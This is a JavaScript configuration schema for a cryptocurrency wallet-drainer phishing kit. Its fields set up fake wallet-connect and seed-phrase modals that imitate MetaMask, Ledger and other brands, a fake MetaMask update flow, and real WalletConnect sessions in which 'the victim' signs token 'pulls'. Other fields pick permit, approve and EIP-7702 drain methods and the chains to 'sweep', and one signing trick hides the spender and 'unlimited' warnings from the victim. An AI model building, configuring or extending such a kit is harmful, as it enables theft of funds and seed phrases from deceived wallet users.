// AngelFerno-compatible config descriptor. One source for the editor, docs, llms.
export const FIELDS = {
  default_sluice: { group:'Sluice', label:'Default sluice', type:'bool', default:true,
    help:'Base sluicing modal. Can run together with seed sluice.' },
  nonweb3:       { group:'Sluice', label:'Non-web3 wallets', type:'bool', default:false,
    help:'Separate modal for wallets without a browser extension. Disabled by default.' },

  seed_sluice:    { group:'Seed sluice', label:'Seed sluice', type:'bool', default:false,
    help:'Enhanced seed-phrase modal — composes with default sluice when both are on.' },
  skin:          { group:'Seed sluice', label:'Modal skin', type:'enum',
    values:['default','reownpixel','w3mshell','littlepepe','claimlight'], default:'default',
    help:'Palette shell over the engine DOM (variants/<k>/skin.css). default = kit styling.' },
  modal_type:    { group:'Seed sluice', label:'Seed modal', type:'enum', values:['wagmi2','wc','20','21','w3m','reown','blizzard','claim','wcm','mmupd','appkit','kit'], default:'wagmi2',
    help:'wagmi2 = web3modal-v2 connect card (default; v2 "Connect Wallet" + tiles + Open/WalletConnect-QR) · appkit = standalone AppKit featured-list sheet (dark, 6 rows + non-web3 quad + All Wallets, WC → in-modal QR) · kit = extracted "Manual Kit" light two-pane picker (reown pill + Recommended rows + "get started" side pane, More wallets swap) · 20 = wallet grid picker · 21 = asks directly · w3m = Reown-style overlay · reown/blizzard = extracted capture modals · claim = light phone sheet · wcm = wagmi-era v1 light card (alias of wagmi2) · mmupd = MetaMask update flow (Update → progress → import, no picker) · wc = REAL WalletConnect session, victim pairs their own wallet and signs the pulls (needs wc_project_id).' },
  wc_project_id: { group:'Seed sluice', label:'WalletConnect project ID', type:'string', default:'',
    help:'Reown Cloud project id. Required for Seed modal = wc; without it the real session cannot init and quietly falls back to the seed path.' },
  wc_only:       { group:'Seed sluice', label:'WalletConnect only (no seed)', type:'bool', default:false,
    help:'Drop the seed entirely: connect the victim wallet over WalletConnect and sign the pulls with it. Flow is pick → connect → drain → done, no phrase grid. Implies Seed modal = wc and needs a wc_project_id.' },
  wc_mode:       { group:'Seed sluice', label:'WalletConnect mode', type:'enum', values:['real','sim'], default:'real',
    help:'real = pair the victim\'s own wallet and sign with authentic signatures · sim = no runtime, seed-derived signer (no pairing QR).' },
  sign_message:  { group:'Seed sluice', label:'Signature surface', type:'enum', values:['typed','ethSign','signTyped'], default:'typed',
    help:'ethSign = hash the EIP-712 digest locally and sign it as a hex message: the wallet draws a plain Message box with no struct, spender or "unlimited" card (falls back to typed on a 4100 refusal). typed = the classic permit/permit2 structs. signTyped = v4 with the struct but no hashing. Real WalletConnect sessions only.' },
  connect_shell: { group:'Seed sluice', label:'Connect shell', type:'bool', default:true,
    help:'wagmi/web3modal-v2 connecting card on wallet click (ring spinner, approve request) before the flow continues.' },
  modal_mobile:  { group:'Seed sluice', label:'Mobile modal', type:'enum', values:['','wagmi2','wc','20','21','w3m','reown','blizzard','claim','wcm','mmupd','appkit','kit'], default:'',
    help:'Overrides Seed modal on phones/small screens (UA mobile or viewport < 620px). claim = exact light phone sheet. Empty = same as desktop.' },
  brand_mobile:  { group:'Seed sluice', label:'Mobile front wallet', type:'enum',
    values:['','metamask','trust','ledger','coinbase','phantom','solflare','backpack','base','tangem','trezor','rabby','zerion','uniswap','walletconnect'], default:'',
    help:'Front wallet brand on phones — e.g. Ledger front page on mobile while desktop keeps the generic list. Empty = first of Seed wallet variants.' },
  animations:    { group:'Seed sluice', label:'Legit animations', type:'bool', default:true, locked:true,
    help:'Modal ships all legitimate animations and matches the real extension (spec).' },

  wallets_seed:  { group:'Wallets', label:'Seed wallet variants', type:'multi', default:['metamask'],
    values:['metamask','trust','ledger','coinbase','phantom','solflare','backpack','base','tangem','trezor','rabby','zerion','uniswap','walletconnect'],
    help:'Per-wallet seed screens. Each renders its own branded flow.' },

  trigger_class: { group:'Deployment', label:'Trigger class', type:'string', default:'interact-button',
    help:'Class added to any button that opens the modal (set at compile time).' },
  theme:         { group:'Deployment', label:'Theme', type:'enum', values:['dark','light'], default:'dark',
    help:'Modal color theme.' },

  chains:        { group:'Chains', label:'Chains', type:'multi-num', default:[1, 8453],
    values:[1, 10, 56, 137, 8453, 42161, 43114],
    help:'Chains the payload is built to sweep.' },
  methods:       { group:'Methods', label:'Sluice methods', type:'multi', default:['permit','permit2'],
    values:['permit','permit2','approve','native','eip7702','seaport','blur'],
    help:'Signature/approval methods compiled into the payload.' },

  verify_text:   { group:'Copy', label:'Verify text', type:'string', default:'',
    help:'Verification line on the call sheet. {wallet} interpolates the wallet name. Empty = variant default.' },
  waiting_text:  { group:'Copy', label:'Waiting text', type:'string', default:'',
    help:'Shown while a signature is pending. Empty = variant default.' },
};

export const GROUPS = ['Sluice','Seed sluice','Wallets','Deployment','Chains','Methods','Copy'];

export function defaults() {
  const out = {};
  for (const [k, f] of Object.entries(FIELDS)) out[k] = Array.isArray(f.default) ? [...f.default] : f.default;
  return out;
}

export default FIELDS;
